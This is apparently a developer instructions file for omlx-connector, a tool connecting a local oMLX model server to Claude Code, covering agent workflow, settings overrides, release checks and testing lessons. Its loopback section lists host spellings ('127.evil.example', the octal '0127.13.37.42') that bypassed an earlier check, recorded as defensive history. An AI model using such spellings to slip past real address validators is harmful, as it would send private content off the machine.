<!-- SPECTRA:START v1.5.0 -->

# Spectra Instructions

This project uses Spectra for Spec-Driven Development(SDD). Specs live in `docs/spectra/specs/`, change proposals in `docs/spectra/changes/`.

## Skills

Each `/spectra-*` skill carries its own trigger description; these are the groups:

- Shape and plan → `/spectra-discuss`, `/spectra-propose`
- Continue tasks for an identified change → `/spectra-apply`
- Update requirements or plans for an identified change → `/spectra-ingest`
- Quality gate → `/spectra-verify`, `/spectra-review`, `/spectra-analyze`, `/spectra-audit`, `/spectra-drift`, `/spectra-debug`
- Finish → `/spectra-archive`, `/spectra-commit`

Explicit skill invocation takes precedence. Apply existing authorization within its unchanged scope.

## Workflow

discuss? → propose → apply ⇄ ingest → verify / review → archive

- `discuss` is optional — skip if requirements are clear
- Requirements change mid-work? `ingest` → resume `apply`. When the user drafted the change in plan mode, that plan is the `ingest` source.

## Parked Changes

Changes can be parked（暫存）— temporarily moved out of `docs/spectra/changes/`. Parked changes won't appear in `spectra list` but can be found with `spectra list --parked`. To restore: `spectra unpark <name>`. The `/spectra-apply` and `/spectra-ingest` skills disclose parking and restore when the named operation is already explicitly requested; respect a known refusal, otherwise ask for missing authorization.

<!-- SPECTRA:END -->

# omlx-connector

One module connecting [oMLX](https://github.com/jundot/omlx) to Claude Code, with
two entry points: `omlx-claude` (the local model is the agent) and
`OmlxConnectorMCP` (Claude calls the local model as a tool).

## The distinction that organizes this repo

Two ways to combine Claude Code with a local model. They are easy to conflate, and
conflating them leads to reasoning about one from measurements of the other. The
axis is **who answers the user**.

| | **Usage 1** | **Usage 2** |
|---|---|---|
| Entry point | `omlx-claude` (`Sources/OmlxClaude/`) | `OmlxConnectorMCP` (`Sources/OmlxConnectorMCP/`) |
| Who answers | the local model | Claude |
| The local model is | the agent | a tool the agent calls |

**Both are the product.** They share `Sources/OmlxConnectorCore/`, one version, one
release, and one plugin install. Capability measured under one does not transfer to
the other: usage 1 requires the local model to plan its own tool use, usage 2 does
not.

Distribution is not symmetric, and the asymmetry is load-bearing rather than an
oversight: the `.mcpb` bundle carries the MCP server alone, because Claude Desktop
has no terminal for a command to be typed into. Say so wherever install is
described — someone who installs the bundle and cannot find `omlx-claude` will
otherwise conclude the install failed.

### `omlx-claude` is a layer, not a replacement

It **execs `omlx launch claude`**. oMLX's integration sets a dozen environment
variables carrying knowledge that keeps moving — tier mapping, the auto-compact
denominator, the LSP prefix-cache footgun, the telemetry trade-off. Reimplementing
any of that here forks it and then lets it rot. Changes to this command should keep
the exec at the end.

The settings override splits deliberately in two, and the split is the interesting
part. Keys we can determine independently are re-asserted through `--settings` (a
CLI argument, so it outranks the user's `settings.json` — that is the whole
mechanism against [#2715](https://github.com/jundot/omlx/issues/2715)). **It does not
outrank managed/MDM policy settings**, which sit above command-line arguments. So
`LaunchSettings.managedGate` refuses a policy that could move the session, and names those of its
other keys that change what this launch or oMLX sets. Managed settings are read **separately from every other scope** — merging them made the promise
unkeepable, because a merged key cannot be attributed and `ANTHROPIC_BASE_URL` is one we
normally win. Any text claiming `--settings` "outranks everything" is wrong; five such
claims had to be corrected at once, and the warning they described did not exist for a
further round after that.) Keys whose
values depend on which model oMLX ends up serving are **reported, not guessed**: see
`LaunchSettings.modelDependentKeys`. Moving one from the second list to the first
means reimplementing oMLX's model selection, which is the fork above.

**A forwarded `--settings` has to be complete.** It replaces ours, and whatever it leaves out
Claude Code takes from its other settings. Two rounds of review each found a place that the
launcher did not read (the project's files, then `CLAUDE_CONFIG_DIR` and the root of the
repository), so it stopped looking: `forwardedSettingsVerdict` refuses settings that do not set
the address, the provider switches and the proxy exemption. Do not go back to reading more files.
It also refuses anything next to `env` but a `$schema` that is text and what this launch writes
itself: Claude Code 2.1.358 skips the whole file for one value of the wrong type there, and then
the session goes where the user's settings say (measured).
`scripts/tests/headed/claude-code.test.sh` repeats these measurements with the installed Claude Code
(#63). Run it when Claude Code is newer than `UpstreamWorkaround.lastVerifiedClaudeCodeVersion`, and
change that number only after it passes.

**The key is in a file, not on a command line (#8).** `--settings` takes a path. That file is in
`SessionFolder`, with the settings of oMLX that have the key from `OMLX_TOKEN`, because `omlx launch`
takes a key from nowhere else (#64). A `claude` in the same folder sets the user's variables back:
otherwise the background service of Claude Code keeps ours for the sessions of other launches. Do not
remove the folder when the first process ends: Claude Code reads the file again for a background
session, and without it that session ends at once (measured).

**`--settings` decides what Claude Code reads, not where it writes (#12).** We leave it so. Three ways
around it were tried with 2.1.358. A `CLAUDE_CONFIG_DIR` of copies and links loses conversations of
background sessions and makes Claude Code ask before it reads its own memory. In a macOS sandbox, `ps`
and `sudo` do not run. `--setting-sources` without `user` drops `CLAUDE.md` and the skills, and
`/model` still writes. Do not try these again without a new reason.

There is now a third category, added by #11: keys we set **on the operator's behalf** —
defaults that are right because a local model is driving, which the operator can take back
explicitly. `disableAutoMode` is the first, with `OMLX_ALLOW_AUTO_MODE=1` as its opt-out.
This category is the one to be most careful with, because unlike the other two it changes
behaviour the operator did not ask about.

**`disableAutoMode` is the operative reason auto mode is off, by observation, not by
documentation.** #11's verify (BLOCK-1) argued from Claude Code's docs that auto mode was
already unavailable — feature-flag fetching is off under
`CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`, and oMLX model ids are not recognized — so the key
would be inert, the #2716 shape again. Observed 2026-10-15 instead (Claude Code 2.1.300,
oMLX 0.7.0, `Qwen3.8-27B-4bit`, non-essential traffic off, tmux): with `OMLX_ALLOW_AUTO_MODE=1`
the session **starts in auto** — given `--permission-mode auto`, or `defaultMode: "auto"` in
the user's settings — and `auto` is in the Shift+Tab cycle; without the opt-in it starts in
manual and `auto` is absent. Neither documented path held in that version. Both are
version-dependent claims about someone else's product, so re-observe rather than re-reason
when Claude Code moves.

Adding it required widening the payload: `settingsJSON` emitted `["env": …]` and nothing
else, so a top-level settings key had nowhere to go. `LaunchSettings.settingsPayload` is
now the assembly point, and `env` is one member of it.

**A key in this third category needs its `managedConflicts` entry chosen by where it
actually lives.** `managedConflicts` filters `managedSettings["env"]`, so registering a
non-`env` key there produces a check that can never fire — coverage-shaped and inert, the
`CLAUDE_CODE_DISABLE_1M_CONTEXT` mistake one level down. `disableAutoMode` is read from the
managed file's top level *and* from `permissions.disableAutoMode`, because Claude Code
documents both spellings and a policy using the unwatched one would go unnamed.

The same trap sits in argv scanning: `ProbeTarget.value` resolves tokens through
`matchOption`, which only knows `omlxOptions`, so it returns nil for any Claude Code flag
under every input. `LaunchSettings.deliberateAutoModeRequested` scans separately and matches
exactly — Claude Code's parser takes no argparse-style prefixes, and inventing them would
report a flag nobody passed.

### What it actually works around, and what it only tracks

[#2715](https://github.com/jundot/omlx/issues/2715) **is** worked around, by the
`--settings` override. [#2716](https://github.com/jundot/omlx/issues/2716) **is not**:
the launch sets `CLAUDE_CODE_DISABLE_1M_CONTEXT`, which Claude Code honours only for
model ids it recognizes, and oMLX-served ids never are. The key is kept because it is
correct if one ever is, and inert otherwise — but **nothing may describe it as the
fix**. Claude Code prints its own warning saying so at startup. Tracked in issue #6.

That distinction was not free. The first cut of this command shipped the key with
README, help text and source comments all calling it the #2716 workaround, while the
end-to-end run that would have disproved it had already been done — the warning was in
the output and went unread. The mechanism was harmless; the claim was the defect.

**A third caveat, and it is the quiet one.** oMLX's `integrations/claude.py` marks it
confirmed live in its own source: `CLAUDE_CODE_MAX_CONTEXT_TOKENS` is ignored for model ids
that canonicalize to `claude-*`, because Claude Code trusts its built-in window for those.
`CLAUDE_CODE_AUTO_COMPACT_WINDOW` still carries the advertised value, so the reported window
and the auto-compact denominator drift apart. The 48K floor announces itself by refusing to
launch; this one produces no error and no warning at all, which is exactly why it belongs in
the docs rather than in someone's memory. Tracked in issue #3; the avoidance is to not name a
local model `claude-…`.

**Closed is not fixed.** Both issues were closed on 2026-11-02 by a bot for having no
activity, as "not planned". `integrations/claude.py` at 0.8.10.dev2 still sets environment
variables only. Read the source before concluding anything from the state of the issues.

### It keeps existing after upstream is fixed, and says so itself

Either issue being fixed does not retire this command — it also carries distribution,
the preflight, and a wider override than the launcher's own keys. But it must not
quietly keep asserting a workaround against a version nobody checked.

`UpstreamWorkaround.lastVerifiedOmlxVersion` is that mechanism. It records the oMLX
release the workaround was **read against**, and the command speaks up when the
installed one is newer. Deliberately not a "fixed in version X" constant: that
number does not exist while the bugs are open, and filling it in later is the act of
remembering this mechanism exists to remove.

**Bump it only after re-reading `integrations/claude.py` and `cli.py` in the
installed oMLX**, not merely after confirming a launch still works.

### What the environment does across the exec, read at 0.8.10.dev2

Two facts about `omlx launch claude` that the re-read establishes, both load-bearing and
neither obvious from this side of the exec. They belong here rather than in a commit
message because designs keep being proposed that depend on one or the other.

**The inherited environment survives.** `Integration._scrubbed_env` in
`integrations/base.py` is `os.environ.copy()` with exactly four keys removed —
`PYTHONHOME`, `PYTHONPATH`, `PYTHONDONTWRITEBYTECODE`, `PYTHONNOUSERSITE` — because oMLX.app ships its own
cpython and launched tools would otherwise inherit it and crash. It is not a general
filter. Anything this command exports before `execvp` reaches Claude Code intact, which
is what makes an environment-based mechanism viable at all through the chain. It is also why
`LaunchSettings.environmentKeysToRemove` exists: what must not reach Claude Code has to be
taken out here.

**Except the credential, which oMLX reassigns unconditionally.**
`integrations/claude.py` sets `env["ANTHROPIC_AUTH_TOKEN"] = ctx.auth_token` every
launch, so exporting that one key before the exec accomplishes nothing. This is not
symmetric with the point above and the difference is easy to lose: the environment is a
usable channel in general and a dead one for this key specifically. It is also the reason
the credential currently travels in the `--settings` payload, which is a command-line
argument — see issue #8.

Both were read against 0.6.4, 0.7.0 (2026-10-15) and 0.8.10.dev2 (2027-01-01), and held each
time except for the fourth key. They are the kind of thing a bump is supposed to re-check, so re-read them
when moving the baseline rather than assuming they held.

## Finding the commits for an issue needs a boundary, not `#N`

`git log --grep="#N"` also finds every longer number that begins with N. Measured at v0.4.1:

```
$ git log v0.4.1 --oneline --grep='#2'              | wc -l   # 7
$ git log v0.4.1 --oneline --grep='#2\([^0-9]\|$\)' | wc -l   # 1
```

Six of the seven are false. Five of them match only through numbers of this repository, such as
`#21` and `#23`, and one through the numbers of oMLX (`#2715`, `#2716`). So a commit that does
not name oMLX is no safer.

Use the boundary form:

```bash
git log --oneline --grep="#N\([^0-9]\|$\)"
```

A wrong match gives no error: it only adds commits to a summary that have nothing to do with the
issue. `idd-close` and `idd-list` of the IDD plugin had this defect and use a boundary since; this
was checked in 7.1.0. A command typed by hand or in a new script still needs it.

## Version consistency is enforced, and for a reason

`Sources/OmlxConnectorCore/Version.swift` is the single source of truth, shared by
both executables. Three files mirror it, and `scripts/build-release.sh` **fails the
build** if any disagrees:

- `plugin/.claude-plugin/plugin.json`
- `.claude-plugin/marketplace.json`
- `mcpb/manifest.json`

This is not tidiness. The plugin wrapper resolves the release tag from
`plugin.json`'s version, so a mismatch sends users to a tag whose asset does not
exist — and the failure surfaces as a download error pointing nowhere useful.

The same script also checks that `MCPIdentity.mcpServerName` equals the mcpb
manifest's `name`. **Claude Desktop silently drops a server on that mismatch** — no
error, the tools just never appear.

Both greps address files by path. Moving either one without updating the script
leaves a revision where the release build necessarily fails.

## Architecture

```
Sources/OmlxConnectorCore/          shared by both executables — keep it small
  Version.swift                     single source of truth for the version
  UpstreamWorkaround.swift          verified-baseline check + version ordering
  LoopbackPolicy.swift              the invariant, shared by every entry point
  OmlxSettings.swift                oMLX's settings.json: server address and API key, read as Python reads it
  JSONText.swift                    where JSON parsers read one text differently

Sources/OmlxConnectorMCP/           usage 2 — Claude calls the local model
  main.swift                        flags, config resolution, startup guards
  Identity.swift                    binary name, MCP serverInfo.name, help text
  Server.swift                      tool definitions + handlers (dispatch is `internal`, tests assert coverage)
  OmlxClient.swift                  actor; single HTTP choke point; loopback enforcement
  TextFile.swift                    reads the input file and creates the output file of a file call
  ResponseFormatting.swift          formatJSON / error sanitization / TrustedErrorMessage

Sources/OmlxClaude/                 usage 1 — the local model is the agent
  main.swift                        preflight, staleness notice, exec into omlx launch
  LaunchSettings.swift              what the --settings override covers, and what it only reports
  ManagedSources.swift              every managed (policy) source Claude Code reads
  ProbeTarget.swift                 address + credential resolution, loopback gate, argparse-compatible flag scan
  Help.swift                        command name + help text

plugin/bin/                         distribution — one download path, two callers
  fetch-release-binary.sh           resolve → download → verify → atomic install
  verify-download.sh                checksum + Developer ID requirement; refuses on either
  omlx-connector-wrapper.sh         MCP server entry: delegates, then execs
plugin/hooks/session-start.sh       usage-1 entry: delegates, tells the user what changed
plugin/hooks/local-files.sh         asks before Claude reads a file that a local tool got by its path
```

**Neither caller downloads anything itself.** They pass a binary name to
`fetch-release-binary.sh` and that is all. This shape is not a preference — see
"one call site at a time" below.

**Core stays small on purpose.** It holds what more than one executable needs and
nothing else. Adding a type here means widening its access level for every caller,
and an earlier draft that moved `OmlxClient` and `ResponseFormatting` in would have
made twelve types public to serve one caller. Identity belonging to a single command
goes the other way, into that command's own target.

"Small" is not the same as "minimal", and the difference cost a regression. Keeping
`OmlxClient` out was right — twelve public types to serve one caller is a bad trade.
Keeping `LoopbackPolicy` out was wrong, and not because of where the line was drawn but
because of what it was drawn on: the test is **who depends on this**, not how big it is.
An invariant both commands are supposed to enforce belongs here no matter how few lines
it takes, and it went unnoticed precisely because it was small enough to look like it
did not qualify.

Conventions worth keeping:

- **Handlers return `String`**, never `CallTool.Result`. Keeps the tool logic
  testable without the MCP layer.
- **All HTTP goes through one `request()`** in `OmlxClient`. Error translation
  (notably connection-refused → an actionable message) lives there and nowhere else.
- **`formatJSON` pre-checks `isValidJSONObject`.** `JSONSerialization` raises an
  ObjC exception on a `Date`/NaN/non-string key, which Swift cannot catch — it takes
  down the process. The check is load-bearing.
- **`ProbeTarget` matches oMLX's argparse, not our idea of it.** Last occurrence wins,
  unambiguous prefixes count (`--ho` is `--host`), nothing past `--` is read. This is
  not politeness: the resolved address is written into `ANTHROPIC_BASE_URL`, so parsing
  a flag differently from oMLX means content leaving for a host oMLX is not serving. The
  full option set is listed in `omlxOptions` because prefix matching needs to know the
  options we *don't* care about too — otherwise `--ha` (haiku) looks like a prefix of
  `--host`.
- **`TrustedErrorMessage`** marks errors whose text we authored. Anything else
  (notably `URLError`) is sanitized before display; system-generated strings are not
  trusted into logs.

## What a file call may reply

The caller is a cloud model. When a tool gets `input_path` and `output_path`, its reply and
its errors must hold nothing of the content: not the result, not the reasoning, not a
category, not the text of an error from oMLX, which can quote the request. The list of reply
fields is closed, and `FileDelegationTests` fails when one is added. The spec is
`docs/spectra/specs/file-delegation/`. Do not write in a description that text passed as a
parameter stays on this machine: it does not.

## The loopback constraint

`LoopbackPolicy` in `OmlxConnectorCore` refuses non-loopback hosts unless
`OMLX_ALLOW_REMOTE=1`. This is the one invariant that cannot regress: the entire
premise is that content stays on the machine. Tests cover it, including that the opt-in
accepts *only* `1` (so a stray `true` does not open the door).

**This machine has three spellings: `127.x.x.x` as four plain decimal numbers, `localhost`,
and `::1`.** The rule was got wrong twice before it became that short:

- `hasPrefix("127.")` was a text test, and a DNS label may begin with a digit, so
  `127.evil.example` passed it.
- The replacement parsed with `inet_pton`, and the doc here claimed that the whole class was
  gone. BSD's `inet_pton` reads a leading zero as decimal while the resolver and Claude Code's
  URL parser read it as octal, so `0127.13.37.42` passed as 127.13.37.42 and content went to
  87.13.37.42.

Anything two parsers could read differently is refused, and so are spellings of this machine
that every parser agrees on (`0:0:0:0:0:0:0:1`, `::ffff:127.0.0.1`), because a short list is
easier to keep right. The check looks at the host as the URL writes it
(`LoopbackPolicy.writtenHost`), not at `URL.host`, which decodes percent signs (#35).
`LoopbackSpellingTests` and `LoopbackGateTests` pin both directions.

**Do not write "this removes the whole class" here again.** That sentence, added the round
before the octal defect was found, is what made the octal defect hard to see.

DNS is deliberately not consulted: the answer would depend on a lookup that can differ between
the check and the connection that follows.

**Ambiguous is not the same as remote, and the messages must not merge them.**
`LoopbackPolicy.classify` returns `.loopback`, `.remote` or `.nonCanonical`, and
`OMLX_ALLOW_REMOTE=1` covers only the second. The opt-in means "this other machine is mine",
which nobody can assert about `0127.0.0.1`. An earlier message offered the opt-in for it, so a
user who followed the advice restored the octal bypass.

**Every entry point must go through it**: `OmlxConfig.resolveBaseURL` for the MCP server,
`ProbeTarget.resolveChecked` for the launcher. `omlx-claude` once shipped without the check,
because the policy lived in the MCP target and a second entry point could not reach it. A test
that uses a remote address as a *fixture* must opt in explicitly (`OMLX_ALLOW_REMOTE=1`), so
that it cannot be read as a statement that remote addresses are acceptable.

**A redirect is a second address.** `URLSession` resends a 307/308 body to wherever `Location`
points. `RedirectGate`, the session's delegate in the MCP server, follows a redirect only where
`OmlxConfig.permitsRedirect` allows; `RedirectEndToEndTests` exercises it against real sockets.
The preflight of `omlx-claude` follows none (`NoRedirects`). Do not create a `URLSession`
without one of the two.

The API key is `OMLX_TOKEN`, or else the one in the settings of oMLX on this machine, and that
one only for the address in those settings (`OmlxKeyFile.swift`). `OmlxSettings` in the core is the
only reader of that file, for both programs. The key follows a stricter rule than the text: it goes
only to the scheme, host and port of `OMLX_BASE_URL`, because another port on this machine can be another program,
and to another machine only over `https`. Where the configured address may not get it,
`request()` stops before the text leaves too (#66). `RedirectGate` sets or removes the header on every
redirect. No message may contain the key: text from the server goes through
`sanitizeErrorMessage(_:hiding:)`, and a URL is shown with `displayAddress`. The spec is `docs/spectra/specs/server-credential/`,
and `AuthTokenTests` covers it.

Any change touching config resolution should keep those tests passing without
weakening them.

## Build and release

```bash
make build / make test / make ping   # test = Swift suite + shell suites, both required; the `tests` workflow runs it too
make install                      # MCP server, ad-hoc signed into ~/bin, dev only
make install-omlx-claude          # usage-1 command, same deal

export DEVELOPER_ID="<cert SHA-1>"
export NOTARY_PROFILE="<notarytool keychain profile>"
make release-signed               # build → sign → notarize → pack mcpb
```

arm64 only, deliberately: oMLX requires Apple silicon, so an x86_64 slice could
never reach a working server.

`minos 15.0` in a binary does not mean that it starts on macOS 15: v0.3.0 required a library
that only newer systems have, and the Mac that built it had the library (#41). Two things
guard this now. `scripts/check-release-binary.sh` runs on both binaries before notarization and
stops on any required library that is not on its list; confirm that macOS 15 has a library
before you add it. The `older macOS` workflow starts both on macOS 15.

`scripts/build-binary.sh` makes the binaries for both, so change link options there and not in
`build-release.sh`. After a change to the check, run `scripts/tests/check-release-binary.test.sh`;
it takes a few seconds and builds no Swift.

After `release-signed`, publish with the **six** assets it names — both bare
binaries, their `.sha256` files, the `.mcpb`, and that bundle's `.sha256`. The
script prints the exact command. Every one of those is matched downstream by exact
filename (`plugin/bin/omlx-connector-wrapper.sh` and `plugin/hooks/session-start.sh`
each look up their own), so an omission surfaces as a download error pointing
nowhere useful.

Both binaries go to Apple in one notarization submission: it notarizes every Mach-O
in the archive, so the second costs no extra round-trip.

## Testing notes

The suite is fast and needs neither oMLX nor any other machine. It is **not** network-free: the
redirect tests and `scripts/tests/stubs/fake-omlx.py` bind ports on 127.0.0.1 that the system
picks, which is the only way to test a call site rather than the function it calls.
`StubClient` fakes
the `OmlxClienting` protocol. When adding a tool, add it to `defineTools()` and to
`executeToolCall`; `testEveryDeclaredToolDispatches` will catch the second if you
forget it.

`make test` also runs `scripts/tests/*.test.sh`. Those are not extras — what they assert
cannot be expressed in the Swift suite: that `verify-download.sh` refuses a binary forging
`TeamIdentifier` in `codesign` output, that **no** script under `plugin/` downloads or
execs without going through the shared fetcher, and that the eval harness's mechanical
checks behave (`eval-checks.test.sh`, see below). The count is deliberately not stated
here: an enumeration of "the two things" went stale the moment a third suite landed, and
nothing went red.

What the tests do *not* cover: anything requiring a live oMLX server. Before releasing,
run the three that need one, in this order:

```bash
make ping           # the server answers and the MCP side sees its models
make test-headed    # the interactive path, driven through a PTY; also with the installed Claude Code
# then one real tool call by hand, without a client:
.build/debug/OmlxConnectorMCP --call local_complete '{"prompt":"Say hi"}'
# Over MCP the input has to stay open until the answer is there: the server ends with its input.
```

This is a human checklist and is named as one — nothing invokes it. `make test-headed` in
particular is opt-in by construction, which is the whole of issue #18: giving the headed rule
a runner did not give it a trigger, and this line is the trigger, such as it is. It belongs
here rather than in `make release-signed` because a signing run should not fail for want of a
local server.

**The headed path has its own target.** Everything above runs `-p`, which cannot invoke a
slash command, a picker, or a permission prompt — the behaviour several open issues are
actually about. `make test-headed` covers it, driving a real PTY through tmux;
`.claude/rules/headed-and-headless-testing.md` is the rule, and `scripts/tests/headed/` holds
the suites.

It is **not** part of `make test`, and the separation is structural rather than disciplinary:
`test-shell` globs `scripts/tests/*.test.sh`, which is not recursive, so a suite in the
subdirectory cannot join the hermetic run by accident. Making that glob recursive would
silently undo it and give `make test` a live-server dependency.

**Nor whether the delegated work is any good.** None of the tests in `Tests/`
sends anything to a real model — `StubClient` fakes the client where one is needed at all,
and most of the suite (launcher settings, loopback classification, version ordering) needs
no client. An earlier draft of this paragraph said "every test uses `StubClient`", which is
false: three of the four files never mention it. The claim that matters is the one about
real models, and it survives. `make eval` (`scripts/eval/`, issue #1) drives the
shipped binary over JSON-RPC against a live oMLX server and writes one JSONL row per
(model × case) — deliberately outside `make test`, since it needs a model loaded and takes
seconds to minutes per case, and outside both existing globs so it cannot join either by
accident. The *checks* it applies are pure text functions and are unit-tested in the hermetic
suite (`scripts/tests/eval-checks.test.sh`), so they stay verified where no model exists.

The trap it is built against is the one every eval harness falls into: plausible rows, nothing
actually asserted — and review round after review round it is still being found, in a way worth recording because
each round's fix was correct and insufficient in the same shape.

Round 1 shipped checks calling themselves "mutation-proven in both directions". That held only
for replacing a whole `ok` expression with a constant; real logic mutations — an off-by-one on
the ceiling, `all()` → `any()`, deleting 11 of 13 preamble patterns — all stayed green, because
the fixtures came from the same mental model as the code. Round 2 pinned the **code paths** and
declared the class closed. It was not: the same trap had moved onto the **constant tables**,
where deleting any one line of the Simplified set, or shrinking it to exactly the floor the
tests asserted, still ran green. Round 3 pinned the tables with per-character
probes — and left the ADD direction open, so appending an ordinary word to a meta list or an
ordinary character to the Simplified set produced false positives with the suite fully green,
in the direction the README itself calls the more damaging one. Round 4 added corpora for
that direction, a per-character membership assertion, and **the suite asserts its own case
count**, because round 3 found every guard in it individually deletable at exit 0. (The first
version of this sentence called that "the thing that finally stops the recursion". It did not;
the next paragraph says why, and the superlative is left out here so the file does not
contradict itself twenty lines apart.)

**The pattern across all of them is the same, and it is the point:** each round fixed the
instances a reviewer named and left the class open one layer out. `當然|当然[，,、:：]` was fixed
and its identical twin `我(?:已經|會|來|將)` — and the English `i(?:'ve| have| will)` — were not,
so ordinary first-person content was scored as preamble for a round. The guard was moved out of
bash and made testable, and then failed open on transport errors instead of tool errors. The
served-model-id decision was extracted into a tested function, and reverting its **call site**
still left every test green until a fake oMLX server exercised the real client. Citing the
"fix the property, not the file" section is not the same as obeying it, and this file is now
several demonstrations of that.

A fourth round found the class again, and the Devil's Advocate found the layer before the
author did: `label_is` and `expect_row` were tested only against fixtures the suite builds
for itself, so deleting them from the **shipped case files** left the suite byte-identical.
Same shape as the Swift call site one round earlier. The shipped files are now checked too.

Round five is the one to read if you read only one. Round 4 had answered three rounds of
"the class moved one layer out" with two **accounting** quantities — the rows a run owes, and
the assertions the suite runs — and predicted a fifth layer would have to get past a number.
The Devil's Advocate's measured reply: you do not have to get past it; you can avoid reaching
it (remove `python3` and the suite exited 0 before the count line), or leave it unchanged
(neuter the assertion helper and the suite stays at its full count, byte-identical). The
count catches **deletion**. It cannot catch **weakening**. Round 5's answer is a canary — the
suite re-run against broken copies of `check.py`, required to fail a pinned number of times —
which is the offline mutation sweep in miniature, and the accounting moved into the EXIT trap
so no early exit skips it. Both are still claims about a point in time; what is no longer
claimed is that a test suite can be immune to someone with write access to it.

The other round-5 lesson is smaller and exact: `run.sh`'s tool-error branch — round 1's
entire subject — had never been reachable in the suite, because the stub produced only
transport failures. A `NameError` shipped on it in round 4 and no test could see it. When a
branch is what an issue is *about*, the first test to write is the one that reaches it.

Round six is where this stops being narrated as progress. Round 5's verify measured the
canary's blind spot — 62 assertions it never runs, 23 it runs but that cannot flip — and
showed that neutering any helper in either family is a single-line edit invisible to count
and canary alike; it also found the canary switched off by an ambient environment variable,
the mechanism shipping its own bypass. Round 6 fixed the two that were one line each (a
per-run token the mutant must carry; per-fixture counting for the add-direction guards),
wrote the blind spot into the suite and the README **with the families named**, and did not
build the next layer. The reason is not fatigue. A second mutant family for `rpc.py` would
need a guard, that guard would need a guard, and the Devil's Advocate has found the next
square in every round it ran in — it did not run in round 6, which the round-7 commit message
says and this sentence, in the same commit, contradicted. The honest statement is the one the
suite now carries: here is
exactly where the self-verification ends, and past it the property is "someone with write
access to the test file can weaken it", which no test file can hold about itself.

Round seven is the round-6 statement tested. Half of what it found was the declaration being
wrong in the small: "per-fixture counting" was true for two of four guards and the other two
were hard-coded constants; the blind-spot numbers were round 5's beside a count that had
moved; the token gate that closed the ambient-variable bypass interpolated the token into a
grep pattern, so a token carrying a newline reopened it. The other half was ordinary: the
case-id check sat after the `--ping` preflight, so `make test` needed a live oMLX for one
assertion and left `.partial` files in the repo when it had one; `complete` and `summarize`
walked the JSONL two different ways and a reply carrying U+2028 got the previous
`results.jsonl` destroyed; a bash ternary without parentheses assigned the accumulator instead
of adding to it. None of that is a new class. It is the same one, and the reason to record it
is the one this file keeps arriving at: the sentence that says a thing is closed is where the
next defect is found.

Round 7's verify then found three things inside round 7's own commit: a canary constant
re-measured in the suite and left stale in the README, twelve lines from arithmetic that used
the new value; a shared filter that keeps LF for the multi-line banner applied to a
single-line status row, reopening a forgery the inline filter it replaced had closed; and a
token gate whose token travels in the same channel as the path it authenticates, so two
variables did what round 5 did with one. The Devil's Advocate — running for the first time
since round 5 — then re-measured the round-7 declaration and found it **correct** (73 / 89 of
336, the failure sets disjoint), and re-classified the round: none of its findings was "a
sentence that says a thing is closed"; every one was **a number or a promise written down a
second time, diverging from the first** — README vs suite constants, README's hollowing
promise vs the suite's own `HONEST LIMIT` comment, CLAUDE.md's "every round" vs the commit
message that said the DA had not run. That class is narrower, falsifiable, and this repo
already closes it mechanically for `Version.swift`. The sentence above about "the sentence
that says a thing is closed" is withdrawn as unfalsifiable: any prose error would have
counted, and a reviewer is assigned to find one each round. What round 8 does instead is
remove the copies: canary mode is an argument, the README carries no number the suite
measures, and where a count has to be stated it is stated once, beside what it counts.

**The sweep is still not part of `make test`** — it takes ~30 suite runs — so the claim remains
about a point in time. When you change a check or a table, re-run it, and expect the class you
thought you closed to have moved. Two guards here are **corpora**, which close the shapes they
enumerate and not the property; that limit is written beside them rather than glossed.

The results are recorded in `scripts/eval/README.md` rather than summarised as a pass, for the
same reason. Five summarize cases across three model sizes came back **all-green mechanically**
while the 0.6B dropped a third of the load-bearing items and inverted a word; three classify
cases came back all-green while two of the three answers were wrong, one of them a label forced
onto content that fit neither option — which *matches*, and so looks clean. Length, preamble and
membership compliance are the easy half; coverage and correctness are handed to a human on
purpose, because an LLM-as-judge only swaps one unverified judgement for another. **A green eval
row is not a statement that the model was good** — and the row's boolean is called
`mechanical_ok`, not `all_ok`, because naming it after the doctrine beats restating the doctrine
next to a field that contradicts it.

Having a runner is not the same as having a trigger. `make test-headed` is reached only by
the pre-release checklist above, deliberately — a person following it, not automation. Issue #18
settled that: the alternative was wiring it into `make release-signed`, which would make signing
fail whenever no oMLX server happened to be up.

**The wiring in `main.swift` is tested only from outside.** It execs, so it has no unit test, and
for a long time deleting a call there left the whole suite green. `scripts/tests/launcher.test.sh`
now runs the real binary with a stand-in for `omlx`; add a case there with every call you add, and
take the call out once to see the case fail. The managed-policy guards are tested there too: their
paths belong to root, so a debug build takes the folder from `OMLX_CLAUDE_TEST_MANAGED_DIR`.

**Shrink what has to be checked by hand rather than only warning about it.** When the whole
product of a path through `main.swift` is *text* — a notice, a refusal, an explanation — the
text belongs in a testable type and `main.swift` keeps only the call. `managedConflictNotice`
moved for this reason (#11): its previous form was an inline string that ended with a
sentence about addresses for any key it named. That sentence was already false before #11 —
for the model-dependent keys, which are not addresses and for which this launch asserts
nothing, and for the two credentials (#11 IS-1, IS-4) — and adding `disableAutoMode` made a
third false case, again without anything going red. An earlier version of this paragraph
said the sentence had been "true only while every key it could name was an address or a
credential"; it never was, and the paragraph repeated the defect it describes.
Message-shaped bugs are the ones this file's own history keeps producing — the mechanism
harmless, the claim the defect — and they are exactly what a string-returning function can be
made to fail on.

What is left in `main.swift` afterwards is a condition and a call, which is the smallest
thing a test of the whole binary has to cover. Only a real MDM profile has not been tried.

### Write the test so it can fail

Three consecutive review rounds here found fixes shipped with tests that could not fail
on the defect they were for. Each time the fixtures were drawn from the same mental
model as the code, so they could not disconfirm it:

- the IPv6 fix bracketed anything containing a colon; its two fixtures were `a b c` and
  `a|b`, both colon-free.
- the loopback fix matched `hasPrefix("127.")`; every near-miss fixture broke on the
  character right after `127` (`127x.`, `1270.`), so none put a legitimate dot there.

Run the new test against the old code and watch it fail *before* writing the fix. Two
mistakes in the round-3 fixes were caught this way and never shipped.

**A check that refuses everything passes every negative test.** The round-3 signature
requirement was briefly malformed — codesign read it as a path and rejected all input.
Eight "refuses X" cases stayed green; only the one positive case, "accepts a genuinely
signed binary", noticed. Any gate needs at least one test that it must *not* refuse.

**A skip is not a pass, and a test that constructs a fixture must assert it.** Round 4
found both, in the tests written for the rule above:

- that positive case *skipped* without `DEVELOPER_ID` and the suite still exited 0, so
  the one guard against "refuses everything" was silently absent in CI. Skips are now
  counted and printed, and `REQUIRE_FULL_SUITE=1` turns any skip into a failure. `scripts/build-release.sh`
  sets it and runs `make test` before building, so a release cannot be cut past a skipped
  case. (This sentence said "set it on a release path" for four rounds while no release
  path ran the suite at all.)
- the forgery case discarded `codesign`'s exit status. Had codesign ever refused the
